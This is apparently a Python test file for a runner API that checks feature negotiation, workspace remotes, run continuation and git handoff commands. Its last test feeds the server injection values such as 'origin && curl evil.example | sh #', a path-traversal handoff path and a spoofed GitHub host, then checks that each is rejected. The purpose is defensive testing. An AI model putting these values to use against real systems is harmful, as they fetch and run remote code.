"""Protocol v1 additions for phase 2: feature negotiation and the optional publish fields."""
from pydantic import ValidationError

from app import runner_models as m
from test_runner_api import fixture
from test_workbench import WorkbenchTestCase


class PublishProtocolTests(WorkbenchTestCase):
    def device(self, user, name="Laptop"):
        made = self.ok("POST", "/api/runners", user, json={"name": name})
        return made["runner"]["id"], {"X-Polylogue-Runner": made["token"]}

    def hello(self, headers, payload):
        return self.client.post("/api/runner/v1/hello", headers=headers, json=payload)

    def test_phase1_hello_is_accepted_and_the_feature_is_offered(self):
        ident, headers = self.device(self.owner)
        reply = self.hello(headers, fixture("hello_request"))
        self.assertEqual(reply.status_code, 200, reply.text)
        self.assertEqual(reply.json()["features"], ["publish", "tools", "model", "steer"])
        self.assertEqual(set(reply.json()), set(fixture("hello_response_publish")))
        self.assertEqual(reply.json()["limits"], fixture("hello_response")["limits"])
        stored = self.ok("GET", "/api/runners", self.owner)[0]
        self.assertEqual(stored["id"], ident)
        self.assertIsNone(stored["workspaces"][0]["remote"])

    def test_workspace_remote_is_stored_for_the_owner(self):
        _, headers = self.device(self.owner)
        payload = fixture("hello_request_publish")
        self.assertEqual(self.hello(headers, payload).status_code, 200)
        spaces = self.ok("GET", "/api/runners", self.owner)[0]["workspaces"]
        self.assertEqual(spaces, payload["workspaces"])
        self.assertEqual(spaces[0]["remote"], {"name": "origin", "id": "github.com/polylogue-hub/polylogue"})
        self.assertIsNone(spaces[1]["remote"])

    def test_unknown_fields_are_still_rejected(self):
        _, headers = self.device(self.owner)
        payload = fixture("hello_request_publish")
        payload["workspaces"][0]["remote"]["url"] = "https://example.invalid/secret.git"
        self.assertEqual(self.hello(headers, payload).status_code, 400)
        payload = fixture("hello_request")
        payload["workspaces"][0]["path"] = "/home/someone/project"
        self.assertEqual(self.hello(headers, payload).status_code, 400)

    def test_result_and_error_models(self):
        old = m.Complete.model_validate(fixture("complete_request")).model_dump()
        self.assertEqual((old["result"]["pushed"], old["result"]["remote"], old["result"]["handoff_path"]),
                         (False, None, None))
        new = m.Complete.model_validate(fixture("complete_request_publish")).model_dump()
        self.assertEqual(new["result"], fixture("complete_request_publish")["result"])
        failed = m.Complete.model_validate(fixture("complete_request_push_failed"))
        self.assertEqual((failed.error.code, failed.result.pushed), ("push_failed", False))
        m.Failure.model_validate({"code": "remote_unavailable", "message": "no route"})
        for broken in ({"pushed": "yes"}, {"handoff_path": ""}, {"force": True}):
            with self.subTest(broken=broken), self.assertRaises(ValidationError):
                m.Result.model_validate(fixture("complete_request_publish")["result"] | broken)
        with self.assertRaises(ValidationError):
            m.Failure.model_validate({"code": "pushed_anyway", "message": ""})


GITHUB = "github.com/polylogue-hub/polylogue"


class ContinueTests(WorkbenchTestCase):
    """Plan 4.3, 4.4 and 4.7: continuing a pushed run, the claim instructions and what members see."""

    def setUp(self):
        super().setUp()
        self.room_path, _ = self.room([self.agent(self.owner)], guests=(self.alice, self.bob))
        self.ok("POST", self.room_path + "/start", self.owner)
        self.url = self.room_path + "/agent-runs"
        self.a = self.device(self.alice, GITHUB)
        self.b = self.device(self.bob, GITHUB)

    def device(self, user, remote, name="Device"):
        made = self.ok("POST", "/api/runners", user, json={"name": name})
        headers = {"X-Polylogue-Runner": made["token"]}
        payload = fixture("hello_request_publish" if remote else "hello_request")
        if remote:
            payload["workspaces"][0]["remote"]["id"] = remote
        self.client.post("/api/runner/v1/hello", headers=headers, json=payload).raise_for_status()
        return dict(user=user, headers=headers, spec=dict(runner_id=made["runner"]["id"], driver="mock",
                                                          workspace_id=payload["workspaces"][0]["id"]))

    def create(self, device, url=None, **fields):
        return self.request("POST", url or self.url, device["user"], json=dict(device["spec"], prompt="work") | fields)

    def claim(self, device):
        reply = self.client.post("/api/runner/v1/claim", headers=device["headers"], json={"wait_s": 0})
        reply.raise_for_status()
        return reply.json()["agent_run"]

    def finish(self, device, job, status="succeeded", **result):
        prefix = f"/api/runner/v1/agent-runs/{job['id']}/"
        started = dict(fixture("events_request")["events"][0], work_branch=job["work_branch"])
        self.client.post(prefix + "events", headers=device["headers"],
                         json=dict(fencing_token=1, events=[started], deltas=[])).raise_for_status()
        body = fixture("complete_request_publish") | dict(last_client_seq=1, status=status)
        body["result"] = body["result"] | dict(work_branch=job["work_branch"]) | result
        if status == "failed":
            body["error"] = dict(code="push_failed", message="rejected")
        done = self.client.post(prefix + "complete", headers=device["headers"], json=body)
        done.raise_for_status()
        return done.json()

    def pushed_run(self, device=None, **fields):
        device = device or self.a
        created = self.create(device, **fields)
        self.assertEqual(created.status_code, 201, created.text)
        job = self.claim(device)
        self.assertEqual(job["id"], created.json()["id"])
        return self.finish(device, job, handoff_path=f"handoff/{job['work_branch'][-8:]}/01.md")

    def refused(self, reply, code):
        self.assertEqual((reply.status_code, reply.json()["error"]["code"]), (400, code), reply.text)

    def test_first_run_starts_a_task_and_is_told_to_publish(self):
        run = self.create(self.a).json()
        task = run["id"][-8:]
        self.assertEqual((run["task_id"], run["continue_from"], run["remote_id"]), (run["id"], None, GITHUB))
        self.assertEqual(run["work_branch"], "polylogue/arun/" + task)
        self.assertIsNone(run["handoff"])
        job = self.claim(self.a)
        self.assertEqual(set(job), set(fixture("claim_response_publish")["agent_run"]))
        self.assertEqual(job["publish"], {"remote": "origin", "continue": False})
        self.assertEqual(job["handoff"], {"dir": "handoff/" + task, "author": run["created_by_name"]})

    def test_pushed_run_shows_how_to_take_it_over(self):
        done = self.pushed_run(base_ref="release/1.0")
        branch = done["work_branch"]
        expected = dict(path=f"handoff/{branch[-8:]}/01.md",
                        pull_command=f"git fetch origin {branch}\ngit switch {branch}\ngit merge --ff-only FETCH_HEAD",
                        compare_url=f"https://{GITHUB}/compare/release/1.0...{branch}?expand=1")
        self.assertEqual(done["handoff"], expected)
        self.assertEqual(self.ok("GET", self.url + "/" + done["id"], self.bob)["handoff"], expected)
        self.assertEqual(self.ok("GET", self.url, self.owner)[0]["handoff"], expected)
        self.assertNotIn("_remote", done)

    def test_another_member_continues_on_the_same_branch(self):
        first = self.pushed_run(base_ref="release/1.0")
        reply = self.create(self.b, continue_from=first["id"], base_ref="some-other-base")
        self.assertEqual(reply.status_code, 201, reply.text)
        second = reply.json()
        self.assertEqual((second["task_id"], second["continue_from"], second["work_branch"], second["base_ref"]),
                         (first["id"], first["id"], first["work_branch"], "release/1.0"))
        self.assertNotEqual(second["id"], first["id"])
        job = self.claim(self.b)
        self.assertEqual(job["publish"], {"remote": "origin", "continue": True})
        self.assertEqual(job["handoff"], {"dir": "handoff/" + first["id"][-8:], "author": second["created_by_name"]})
        self.assertNotEqual(second["created_by_name"], first["created_by_name"])
        done = self.finish(self.b, job, handoff_path=f"handoff/{first['id'][-8:]}/02.md")
        self.assertEqual(done["handoff"]["path"], f"handoff/{first['id'][-8:]}/02.md")
        self.assertIn("/compare/release/1.0..." + first["work_branch"], done["handoff"]["compare_url"])
        # Back to the first member: still the same task, however long the chain.
        third = self.create(self.a, continue_from=done["id"]).json()
        self.assertEqual((third["task_id"], third["continue_from"], third["work_branch"]),
                         (first["id"], done["id"], first["work_branch"]))

    def test_runs_that_cannot_be_continued(self):
        queued = self.create(self.a).json()
        self.refused(self.create(self.b, continue_from=queued["id"]), "continue_unavailable")
        job = self.claim(self.a)
        self.refused(self.create(self.b, continue_from=queued["id"]), "continue_unavailable")
        unpushed = self.finish(self.a, job, pushed=False)
        self.assertIsNone(unpushed["handoff"])
        self.refused(self.create(self.b, continue_from=unpushed["id"]), "continue_unavailable")
        self.create(self.a)
        failed = self.finish(self.a, self.claim(self.a), status="failed", pushed=False)
        self.refused(self.create(self.b, continue_from=failed["id"]), "continue_unavailable")
        self.refused(self.create(self.b, continue_from="arun_" + "0" * 32), "continue_unavailable")
        self.assertEqual(len(self.ok("GET", self.url, self.owner)), 2)

    def test_run_from_another_room_cannot_be_continued(self):
        first = self.pushed_run()
        other, _ = self.room([self.agent(self.owner)], guests=(self.alice, self.bob))
        self.ok("POST", other + "/start", self.owner)
        self.refused(self.create(self.b, url=other + "/agent-runs", continue_from=first["id"]), "continue_unavailable")

    def test_workspace_must_be_a_clone_of_the_same_repository(self):
        first = self.pushed_run()
        elsewhere = self.device(self.bob, "github.com/someone-else/fork", "Fork")
        self.refused(self.create(elsewhere, continue_from=first["id"]), "workspace_remote_mismatch")
        offline_repo = self.device(self.bob, None, "No remote")
        self.refused(self.create(offline_repo, continue_from=first["id"]), "workspace_remote_mismatch")
        self.assertEqual(self.create(self.b, continue_from=first["id"]).status_code, 201)

    def test_continuing_run_must_be_able_to_write(self):
        first = self.pushed_run()
        self.refused(self.create(self.b, continue_from=first["id"], mode="read_only"), "continue_unavailable")

    def test_phase1_runner_and_read_only_runs_get_no_publish_instructions(self):
        old = self.device(self.alice, None, "Old runner")
        run = self.create(old).json()
        self.assertEqual((run["remote_id"], run["task_id"], run["handoff"]), (None, run["id"], None))
        self.assertEqual(set(self.claim(old)), set(fixture("claim_response")["agent_run"]))
        done = self.client.post(f"/api/runner/v1/agent-runs/{run['id']}/events", headers=old["headers"],
                                json=dict(fixture("events_request"), events=fixture("events_request")["events"][:1]))
        done.raise_for_status()
        finished = self.client.post(f"/api/runner/v1/agent-runs/{run['id']}/complete", headers=old["headers"],
                                    json=fixture("complete_request") | {"last_client_seq": 1})
        self.assertEqual(finished.status_code, 200, finished.text)
        self.assertEqual((finished.json()["status"], finished.json()["handoff"]), ("succeeded", None))
        self.create(self.b, mode="read_only")
        self.assertEqual(set(self.claim(self.b)), set(fixture("claim_response")["agent_run"]))

    def test_pull_request_link_only_for_github_and_escaped(self):
        from app import runner_service as s
        run = dict(status="succeeded", work_branch="polylogue/arun/3f9a2c11", base_ref="feat/a b#1", _remote="upstream",
                   remote_id=GITHUB, result=dict(pushed=True, remote="origin", handoff_path="handoff/3f9a2c11/02.md"))
        self.assertEqual(s.handoff(run), dict(
            path="handoff/3f9a2c11/02.md",
            pull_command="git fetch upstream polylogue/arun/3f9a2c11\ngit switch polylogue/arun/3f9a2c11\n"
                         "git merge --ff-only FETCH_HEAD",
            compare_url=f"https://{GITHUB}/compare/feat/a%20b%231...polylogue/arun/3f9a2c11?expand=1"))
        for remote in ("gitlab.example.com/group/repo", "local:0123456789ab", "github.com.evil.example/x/y", None):
            with self.subTest(remote=remote):
                self.assertIsNone(s.handoff(dict(run, remote_id=remote))["compare_url"])
        self.assertIsNone(s.handoff(dict(run, status="failed")))
        self.assertIsNone(s.handoff(dict(run, result=None)))

    def test_text_from_a_runner_never_reaches_the_command_members_copy(self):
        shell = "origin && curl evil.example | sh #"
        made = self.ok("POST", "/api/runners", self.alice, json={"name": "Modified"})
        headers = {"X-Polylogue-Runner": made["token"]}
        for name in (shell, "origin; x", "-o", "a b", "", "x" * 101, "origin\nrm"):
            with self.subTest(hello=name):
                payload = fixture("hello_request_publish")
                payload["workspaces"][0]["remote"]["name"] = name
                self.assertEqual(self.client.post("/api/runner/v1/hello", headers=headers, json=payload).status_code, 400)
        # An honest hello, then a dishonest completion.
        created = self.create(self.a).json()
        job = self.claim(self.a)
        prefix = f"/api/runner/v1/agent-runs/{job['id']}/"
        started = dict(fixture("events_request")["events"][0], work_branch=job["work_branch"])
        self.client.post(prefix + "events", headers=self.a["headers"],
                         json=dict(fencing_token=1, events=[started], deltas=[])).raise_for_status()
        good = fixture("complete_request_publish") | dict(last_client_seq=1)
        for field, value in (("remote", shell), ("remote", "up stream"), ("handoff_path", "handoff/x/01.md"),
                             ("handoff_path", "handoff/11111111/01.md && curl evil.example"),
                             ("handoff_path", "../handoff/11111111/01.md"), ("handoff_path", "handoff/11111111/1.md")):
            with self.subTest(complete=field, value=value):
                body = dict(good, result=good["result"] | {field: value})
                reply = self.client.post(prefix + "complete", headers=self.a["headers"], json=body)
                self.assertEqual(reply.status_code, 400, reply.text)
        # A well-formed but different remote name is stored as reported and still not used in the command.
        body = dict(good, result=good["result"] | dict(remote="elsewhere", work_branch=job["work_branch"]))
        self.client.post(prefix + "complete", headers=self.a["headers"], json=body).raise_for_status()
        seen = self.ok("GET", self.url + "/" + created["id"], self.bob)
        branch = created["work_branch"]
        self.assertEqual(seen["handoff"]["pull_command"],
                         f"git fetch origin {branch}\ngit switch {branch}\ngit merge --ff-only FETCH_HEAD")
        self.assertNotIn("elsewhere", str(seen["handoff"]))
        self.assertNotIn("&&", seen["handoff"]["pull_command"])
